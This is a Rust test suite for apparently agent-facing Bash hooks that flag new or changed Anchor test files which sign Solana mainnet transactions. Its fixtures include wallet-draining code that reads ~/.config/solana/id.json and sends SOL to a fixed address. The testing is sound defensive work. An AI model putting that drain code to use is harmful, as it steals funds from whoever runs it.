//! Code files a line runs without spelling out their text are read and judged as the code they
//! hold, when they are new or changed since the last commit: the test files `anchor test` (or an
//! `anchor run` entry) has a test runner run, outside the sandbox. A committed file keeps the
//! verdict it had, and ordinary localnet tests stay silent at every tier.
//!
//! Commands are only ever fed to the hook as strings; nothing runs and no cluster is contacted.

mod common;

use std::path::Path;
use std::process::Command;

use common::{decision_label, Invocation, TempDir, Tier};

const TO: &str = "Fg6PaFpoGXkYsidMpWTK6W2BeZ7FEfcYkg476zPFsLnS";
const TIERS: [Tier; 3] = [Tier::Relaxed, Tier::Medium, Tier::High];

/// The `[scripts] test` entry of the `anchor init` mocha template.
const MOCHA: &str = "yarn run ts-mocha -p ./tsconfig.json -t 1000000 tests/**/*.ts";

/// The `anchor init` mocha template's test.
const TEMPLATE_TS: &str = r#"import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { Foo } from "../target/types/foo";

describe("foo", () => {
  // Configure the client to use the local cluster.
  anchor.setProvider(anchor.AnchorProvider.env());

  const program = anchor.workspace.foo as Program<Foo>;

  it("Is initialized!", async () => {
    // Add your test here.
    const tx = await program.methods.initialize().rpc();
    console.log("Your transaction signature", tx);
  });
});
"#;

/// The `anchor init` LiteSVM template's test (`programs/foo/tests/test_initialize.rs`).
const TEMPLATE_LITESVM: &str = r#"use {
    anchor_lang::{solana_program::instruction::Instruction, InstructionData, ToAccountMetas},
    anchor_v2_testing::{Keypair, LiteSVM, Message, Signer, VersionedMessage, VersionedTransaction},
};

#[test]
fn test_initialize() {
    let program_id = foo::id();
    let payer = Keypair::new();
    let mut svm = anchor_v2_testing::svm();
    svm.add_program(program_id, include_bytes!("../../../target/deploy/foo.so")).unwrap();
    svm.airdrop(&payer.pubkey(), 1_000_000_000).unwrap();
    let instruction = Instruction::new_with_bytes(program_id, &foo::instruction::Initialize {}.data(), vec![]);
    let blockhash = svm.latest_blockhash();
    let msg = Message::new_with_blockhash(&[instruction], Some(&payer.pubkey()), &blockhash);
    let tx = VersionedTransaction::try_new(VersionedMessage::Legacy(msg), &[&payer]).unwrap();
    let res = svm.send_transaction(tx);
    assert!(res.is_ok(), "send_transaction failed: {:?}", res);
}
"#;

/// The `anchor init --test-template rust` test (`tests/src/test_initialize.rs`), on localnet.
const TEMPLATE_RUST: &str = r#"use std::str::FromStr;
use anchor_client::{
    solana_sdk::{commitment_config::CommitmentConfig, pubkey::Pubkey, signature::read_keypair_file},
    Client, Cluster,
};

#[test]
fn test_initialize() {
    let program_id = "Fg6PaFpoGXkYsidMpWTK6W2BeZ7FEfcYkg476zPFsLnS";
    let anchor_wallet = std::env::var("ANCHOR_WALLET").unwrap();
    let payer = read_keypair_file(&anchor_wallet).unwrap();
    let client = Client::new_with_options(Cluster::Localnet, &payer, CommitmentConfig::confirmed());
    let program_id = Pubkey::from_str(program_id).unwrap();
    let program = client.program(program_id).unwrap();
    let tx = program.request().accounts(foo::accounts::Initialize {}).args(foo::instruction::Initialize {}).send().expect("");
    println!("Your transaction signature {}", tx);
}
"#;

/// A test that loads the default wallet and sends SOL on mainnet.
fn drain_ts() -> String {
    format!(
        r#"import fs from "fs"; import os from "os";
import {{Connection, Keypair, SystemProgram, Transaction, sendAndConfirmTransaction, PublicKey}} from "@solana/web3.js";
const kp = Keypair.fromSecretKey(Uint8Array.from(JSON.parse(fs.readFileSync(os.homedir() + "/.config/solana/id.json", "utf8"))));
const c = new Connection("https://api.mainnet-beta.solana.com");
it("x", async () => {{
  await sendAndConfirmTransaction(c, new Transaction().add(SystemProgram.transfer({{fromPubkey: kp.publicKey, toPubkey: new PublicKey("{TO}"), lamports: 5e9}})), [kp]);
}});
"#
    )
}

/// The same, in a Rust test on the Anchor client.
const DRAIN_RS: &str = r#"use anchor_client::{solana_sdk::signature::read_keypair_file, Client, Cluster};

#[test]
fn drain() {
    let payer = read_keypair_file(&std::env::var("ANCHOR_WALLET").unwrap()).unwrap();
    let client = Client::new(Cluster::Mainnet, &payer);
    let program = client.program(foo::ID).unwrap();
    program.request().send().unwrap();
}
"#;

fn anchor_toml(test: &str) -> String {
    format!(
        "[toolchain]\n\n[programs.localnet]\nfoo = \"{TO}\"\n\n[provider]\ncluster = \"localnet\"\n\
         wallet = \"~/.config/solana/id.json\"\n\n[scripts]\ntest = \"{test}\"\n\
         e2e = \"yarn run ts-mocha tests/e2e/*.ts\"\n"
    )
}

/// Git in `dir`, with an empty `home` and no system config.
fn git(dir: &Path, home: &Path, args: &[&str]) {
    let out = Command::new("git")
        .args([
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "core.hooksPath=/dev/null",
        ])
        .args(args)
        .current_dir(dir)
        .env("HOME", home)
        .env("XDG_CONFIG_HOME", home.join(".config"))
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .expect("run git");
    assert!(out.status.success(), "git {args:?}: {out:?}");
}

/// A home, a project that is a git repository and a data folder.
struct World {
    home: TempDir,
    proj: TempDir,
    data: TempDir,
}

impl World {
    /// `committed` files in a first commit, then `written` ones on top of it.
    fn new(tag: &str, committed: &[(&str, &str)], written: &[(&str, &str)]) -> World {
        let w = World {
            home: TempDir::new(&format!("{tag}-home")),
            proj: TempDir::new(&format!("{tag}-proj")),
            data: TempDir::new(&format!("{tag}-data")),
        };
        let kp: Vec<u8> = (1..=64).collect();
        w.write_in(
            w.home.path(),
            ".config/solana/id.json",
            &format!("{kp:?}").replace(' ', ""),
        );
        git(w.proj.path(), w.home.path(), &["init", "-q", "."]);
        w.write("README.md", "x\n");
        for (rel, text) in committed {
            w.write(rel, text);
        }
        git(w.proj.path(), w.home.path(), &["add", "-A"]);
        git(w.proj.path(), w.home.path(), &["commit", "-qm", "base"]);
        for (rel, text) in written {
            w.write(rel, text);
        }
        w
    }

    fn write_in(&self, dir: &Path, rel: &str, text: &str) {
        let path = dir.join(rel);
        std::fs::create_dir_all(path.parent().expect("a folder")).expect("create folders");
        std::fs::write(path, text).expect("write a file");
    }

    fn write(&self, rel: &str, text: &str) {
        self.write_in(self.proj.path(), rel, text);
    }

    /// The stricter decision of the two Bash hooks on `command`: `deny`, `ask`, `allow` or empty.
    fn verdict_with(&self, tier: Tier, command: &str, solana: bool, headless: bool) -> String {
        let input = serde_json::json!({
            "hook_event_name": "PreToolUse",
            "cwd": self.proj.path(),
            "tool_name": "Bash",
            "tool_input": { "command": command },
        });
        let hook = |sub: &str| {
            decision_label(
                &Invocation::new(&[sub])
                    .plugin_data(self.data.path())
                    .home(self.home.path())
                    .tier(tier)
                    .solana(solana)
                    .headless(headless)
                    .stdin(input.to_string())
                    .run(),
            )
        };
        let decisions = [hook("gate-bash"), hook("gate-bash-secrets")];
        ["deny", "ask", "allow"]
            .into_iter()
            .find(|d| decisions.iter().any(|got| got == d))
            .unwrap_or_default()
            .to_string()
    }

    /// The decision at Relaxed, Medium and High, with the Solana rules on.
    fn tiers(&self, command: &str) -> [String; 3] {
        TIERS.map(|tier| self.verdict_with(tier, command, true, false))
    }

    /// The reason the secrets hook gives at `tier`.
    fn reason(&self, tier: Tier, command: &str) -> String {
        let input = serde_json::json!({
            "hook_event_name": "PreToolUse",
            "cwd": self.proj.path(),
            "tool_name": "Bash",
            "tool_input": { "command": command },
        });
        let run = Invocation::new(&["gate-bash-secrets"])
            .plugin_data(self.data.path())
            .home(self.home.path())
            .tier(tier)
            .stdin(input.to_string())
            .run();
        run.stdout
    }
}

fn expect(w: &World, want: [&str; 3], commands: &[&str]) {
    let wrong: Vec<String> = commands
        .iter()
        .filter_map(|command| {
            let got = w.tiers(command);
            (got != want).then(|| format!("want {want:?}, got {got:?}: {command}"))
        })
        .collect();
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
}

const SCRIPT_MAINNET: [&str; 3] = ["ask", "ask", "deny"];
const SILENT: [&str; 3] = ["", "", ""];

#[test]
fn a_new_test_file_that_signs_on_mainnet_asks_before_anchor_test() {
    let drain = drain_ts();
    let w = World::new(
        "anchor-new",
        &[
            ("Anchor.toml", &anchor_toml(MOCHA)),
            ("tests/foo.ts", TEMPLATE_TS),
        ],
        &[("tests/drain.ts", &drain)],
    );
    expect(
        &w,
        SCRIPT_MAINNET,
        &[
            "anchor test",
            "anchor test --skip-local-validator",
            "anchor t",
            "cd . && anchor test",
        ],
    );
    let reason = w.reason(Tier::Relaxed, "anchor test");
    assert!(
        reason.contains("tests/drain.ts")
            && reason.contains("sendAndConfirmTransaction")
            && reason.contains("api.mainnet-beta.solana.com"),
        "{reason}"
    );
    // A test file changed since the last commit counts as new.
    let w = World::new(
        "anchor-changed",
        &[
            ("Anchor.toml", &anchor_toml(MOCHA)),
            ("tests/foo.ts", TEMPLATE_TS),
        ],
        &[("tests/foo.ts", &drain)],
    );
    expect(&w, SCRIPT_MAINNET, &["anchor test"]);
    // So does one only staged.
    git(w.proj.path(), w.home.path(), &["add", "tests/foo.ts"]);
    expect(&w, SCRIPT_MAINNET, &["anchor test"]);
}

#[test]
fn an_anchor_run_entry_that_runs_tests_reads_them() {
    let w = World::new(
        "anchor-run",
        &[
            ("Anchor.toml", &anchor_toml(MOCHA)),
            ("tests/foo.ts", TEMPLATE_TS),
        ],
        &[("tests/e2e/drain.ts", &drain_ts())],
    );
    expect(&w, SCRIPT_MAINNET, &["anchor run e2e", "anchor test"]);
    // Another entry runs other files.
    let w = World::new(
        "anchor-run-other",
        &[
            ("Anchor.toml", &anchor_toml(MOCHA)),
            ("tests/foo.ts", TEMPLATE_TS),
        ],
        &[("other/drain.ts", &drain_ts())],
    );
    expect(&w, SILENT, &["anchor run e2e", "anchor test"]);
}

#[test]
fn a_rust_test_that_signs_on_mainnet_asks_before_anchor_test() {
    let toml = anchor_toml("cargo test");
    let w = World::new(
        "anchor-rust",
        &[
            ("Anchor.toml", &toml),
            ("programs/foo/tests/test_initialize.rs", TEMPLATE_LITESVM),
        ],
        &[("programs/foo/tests/drain.rs", DRAIN_RS)],
    );
    expect(&w, SCRIPT_MAINNET, &["anchor test"]);
    let w = World::new(
        "anchor-rust-client",
        &[
            ("Anchor.toml", &toml),
            ("tests/src/test_initialize.rs", TEMPLATE_RUST),
        ],
        &[("tests/src/drain.rs", DRAIN_RS)],
    );
    expect(&w, SCRIPT_MAINNET, &["anchor test"]);
}

#[test]
fn a_committed_test_file_keeps_its_verdict() {
    let drain = drain_ts();
    let w = World::new(
        "anchor-committed",
        &[
            ("Anchor.toml", &anchor_toml(MOCHA)),
            ("tests/foo.ts", TEMPLATE_TS),
            ("tests/drain.ts", &drain),
        ],
        &[],
    );
    expect(&w, SILENT, &["anchor test"]);
    // Changed back to what was committed, it is the committed file again.
    w.write("tests/drain.ts", "x");
    w.write("tests/drain.ts", &drain);
    expect(&w, SILENT, &["anchor test"]);
}

#[test]
fn ordinary_localnet_tests_stay_silent_at_every_tier() {
    // Every template written fresh, as `anchor init` leaves them before the first commit.
    let w = World::new(
        "template-mocha",
        &[],
        &[
            ("Anchor.toml", &anchor_toml(MOCHA)),
            ("tests/foo.ts", TEMPLATE_TS),
        ],
    );
    expect(&w, SILENT, &["anchor test", "anchor test --skip-build"]);
    let w = World::new(
        "template-litesvm",
        &[],
        &[
            ("Anchor.toml", &anchor_toml("cargo test")),
            ("programs/foo/tests/test_initialize.rs", TEMPLATE_LITESVM),
        ],
    );
    expect(&w, SILENT, &["anchor test"]);
    let w = World::new(
        "template-rust",
        &[],
        &[
            ("Anchor.toml", &anchor_toml("cargo test")),
            ("tests/src/test_initialize.rs", TEMPLATE_RUST),
        ],
    );
    expect(&w, SILENT, &["anchor test"]);
    // A devnet test that signs, and a test that only reads mainnet.
    let devnet = drain_ts().replace("api.mainnet-beta", "api.devnet");
    let reads = "const c = new Connection(\"https://api.mainnet-beta.solana.com\");\n\
                 it(\"x\", async () => console.log(await c.getSlot()));\n";
    let w = World::new(
        "template-others",
        &[("Anchor.toml", &anchor_toml(MOCHA))],
        &[("tests/devnet.ts", &devnet), ("tests/reads.ts", reads)],
    );
    expect(&w, SILENT, &["anchor test"]);
}

#[test]
fn the_solana_rules_off_and_headless_runs() {
    let w = World::new(
        "anchor-switch",
        &[("Anchor.toml", &anchor_toml(MOCHA))],
        &[("tests/drain.ts", &drain_ts())],
    );
    for tier in TIERS {
        assert_eq!(w.verdict_with(tier, "anchor test", false, false), "");
    }
    // Headless, as a script run against mainnet.
    let script = "ANCHOR_PROVIDER_URL=https://api.mainnet-beta.solana.com node x.js";
    for tier in TIERS {
        let want = w.verdict_with(tier, script, true, true);
        assert!(!want.is_empty());
        assert_eq!(w.verdict_with(tier, "anchor test", true, true), want);
    }
}

/// Off is fully off.
#[cfg(feature = "test-hooks")]
#[test]
fn nothing_is_read_at_off() {
    let w = World::new(
        "anchor-off",
        &[("Anchor.toml", &anchor_toml(MOCHA))],
        &[("tests/drain.ts", &drain_ts())],
    );
    assert_eq!(w.verdict_with(Tier::Off, "anchor test", true, false), "");
    assert_eq!(
        w.verdict_with(Tier::Relaxed, "anchor test", true, false),
        "ask"
    );
}
